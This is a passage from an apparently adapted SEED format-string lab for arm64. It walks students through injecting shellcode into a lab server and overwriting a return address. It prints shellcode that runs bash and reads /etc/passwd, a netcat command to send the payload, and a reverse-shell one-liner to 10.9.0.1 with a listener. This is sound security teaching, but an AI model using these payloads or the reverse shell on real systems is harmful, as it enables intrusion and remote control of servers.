Now the main attack: code injection. You put a piece of malicious code, in its binary form, into the server's memory. Then you use the format-string vulnerability to change the return-address field of a function, so that when the function returns, it jumps to your code. Keep using `10.9.0.5`.

The technique is the one from Task 3: both change a number in memory. Task 3 changed the `target` variable; this task changes the return-address field of a function. Work out the address of that field from what the server prints.

### Understanding the stack layout

To succeed, you need to understand the stack layout when `myprintf()` calls `printf()`. SEED shows it in a figure, which has, from higher addresses to lower ones:

- `main()`'s frame, with `buf[1500]` at its bottom. The input from remote users is stored here. Marker ③ is the start of `buf`.
- `myprintf()`'s frame, with the argument `msg` (a pointer to `buf`) at its top and the saved return address below it. Marker ② is the return address of `myprintf()`.
- `printf()`'s frame, with the format string argument (a pointer to `msg`) at its top. Marker ① is the format string argument. The pointer that `%x` walks along the arguments starts just above ①.

A dummy stack frame, placed there on purpose, sits between `main` and `myprintf`. The figure does not show it.

> **Note:** the answers are for arm64, where a function's return address is kept in the register `x30`. `myprintf()` saves it in its frame, next to the saved frame pointer `x29`. The server prints `x29` as `Frame Pointer (inside myprintf)`. The Concepts step explains [where `printf()` finds its arguments on arm64](#concepts-where-printf-finds-its-arguments-on-arm64).

> **Differs from SEED:** SEED shows the stack layout as a figure; here it is described in words. SEED's picture is for x86, where the format string's address is on the stack. On arm64 it is passed in register `x0`, so there is no ① on the stack and `%x` starts at `printf()`'s saved copy of `x1`. Markers ② and ③ mean the same as in SEED. The questions' answers are for arm64.

> **Questions:** Answer these before you start the attack:
>
> - **Question 1:** What are the memory addresses at the locations marked by ② and ③?
> - **Question 2:** How many `%x` format specifiers do you need to move the argument pointer to ③? Remember, the argument pointer starts from the location above ①.

### Shellcode

Shellcode is the code an attacker injects to launch a shell, usually written in assembly. This lab gives you the binary form of a generic shellcode only, without explaining how it works, because that is not simple. A separate SEED lab, the Shellcode Lab, teaches how shellcode works.

The arm64 shellcode is in `~/lab/attack-code/exploit.py`:

```python
shellcode= (
   "\x0b\x05\x01\x10\x0c\x04\x84\xd2\x73\x01\x0c\xcb\x29\x01\x09\x4a"
   ... (lines omitted) ...
   "\x94\x02\x14\xca\xe2\x03\x14\xaa\xa8\x1b\x80\xd2\xe1\x66\x02\xd4"
   "/bin/bash*"
   "-c****"
   "/bin/ls -l; echo Hello 64; /bin/tail -n 4 /etc/passwd          *"
   "AAAAAAAA"   # Placeholder for argv[0] --> "/bin/bash"
   "BBBBBBBB"   # Placeholder for argv[1] --> "-c"
   "CCCCCCCC"   # Placeholder for argv[2] --> the command string
   "DDDDDDDD"   # Placeholder for argv[3] --> NULL
).encode('latin-1')
```

The shellcode runs the shell program `/bin/bash` with two arguments, `-c` and a command string, so the shell runs the commands in the command string. Each string needs a zero at its end, but the shellcode cannot contain zeros. So each string ends with a placeholder, `*`, which the shellcode replaces with one `0x00` byte while it runs.

To run other commands, change the command string, but do not change its length. The placeholder for the `argv[]` array starts right after the command string, and its position is hard-coded in the binary part of the shellcode: a string of another length would need a new binary part. Add or delete spaces to keep the `*` at the end of the string in the same position.

### Your task

1. Build your input with `~/lab/attack-code/exploit.py`: choose where the shellcode goes in the payload (`start`), and construct the format string where the file says. It saves the payload in `badfile`.
2. Send it to the server, from `~/lab/attack-code`: `cat badfile | nc 10.9.0.5 9090`.
3. Look at the server's log. If your attack works, the server runs the command in your shellcode, and its output appears in the log. SEED's default command prints `Hello 64`.

> **Questions:** How is your format string constructed: what does each part of it do? At what concrete address is your malicious code stored, and where is that in the stack layout?

#### Getting a reverse shell

Running a fixed command is not the goal: you want a root shell on the target server, so that you can type any command you want. The server is a remote machine, so if you simply make it run `/bin/bash`, you cannot control that shell. A reverse shell is the usual way to solve this problem, and the next section explains how to run one. Modify the command string in your shellcode so that you get a reverse shell on the target server.

### Guidelines on reverse shell

The key idea of a reverse shell is to redirect the shell's standard input, output and error to a network connection. The shell then gets its input from the connection and prints its output to the connection. At the other end of the connection is a program the attacker runs, which displays whatever comes from the shell, and sends the shell whatever the attacker types.

Attackers often use `netcat` for this. With the `-l` option it becomes a TCP server that listens for a connection on the port you give it.

1. Start it in the `seed@VM (2)` tab. If `tail` is still running there, stop it first with Ctrl+C.

   ```
   $ nc -nv -l 9090
   Listening on 0.0.0.0 9090
   ```

2. Make the server run this command, which emulates what attackers run after compromising a server:

   ```
   /bin/bash -i > /dev/tcp/10.9.0.1/9090 0<&1 2>&1
   ```

   - `/bin/bash -i`: an interactive shell, with a prompt
   - `> /dev/tcp/10.9.0.1/9090`: the shell's output (file descriptor 1) goes to a TCP connection to port 9090 of `10.9.0.1`, your machine
   - `0<&1`: its input (file descriptor 0) comes from the same connection
   - `2>&1`: so do its errors (file descriptor 2)

3. When the shell starts, `nc` prints `Connection received on 10.9.0.5 ...`, and what you type runs on the server.

> **Note:** your `nc` can listen on port 9090 even though the servers use it too, because each server is on its own host.

> **Differs from SEED:** SEED shows addresses `10.0.2.5` and `10.0.2.6` for this explanation; here the attacker is `10.9.0.1`.

> **Check:** the Check passes when `server-1` has run a program from your payload, or while a program your payload started, such as a reverse shell, is running on `server-1`. It does not read the log text: it looks at which program the server's child ran, and whether a program your payload started is still running. If you use a reverse shell, keep it open while you press Check.
